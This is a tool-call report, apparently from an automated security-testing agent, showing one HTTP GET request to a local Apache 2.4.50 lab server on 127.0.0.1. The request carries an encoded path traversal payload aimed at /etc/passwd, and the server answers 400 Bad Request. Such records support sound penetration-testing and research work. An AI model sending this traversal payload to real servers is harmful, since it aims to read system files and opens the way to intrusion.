# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: cgi_bin_single_encode_traversa
- **Call ID**: 3KZ4XPXfF28BJ5bWGKEwZBItVs9

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |
    GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1
    Host: 127.0.0.1:32809
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Accept: */*
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32809/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd (https=false)
[info] request packet (221 bytes):
GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Accept: */*


[info] remote 127.0.0.1:32809 is open
[info] dns: 241ns, connect: 237.135µs, server: 827.126µs, total: 1.523577ms
[info] response: HTTP/1.1 400 Bad Request (body size: 226)
[info] request packet [size:221] saved to /home/djx/yakit-projects/temp/http-request-2168559174.txt
[info] response packet [size:406] saved to /home/djx/yakit-projects/temp/http-response-58731414.txt
[info] response packet (406 bytes):
HTTP/1.1 400 Bad Request
Date: Tue, 08 Dec 2026 20:49:54 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 226

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
</body></html>

``````````

## STDERR

(empty)
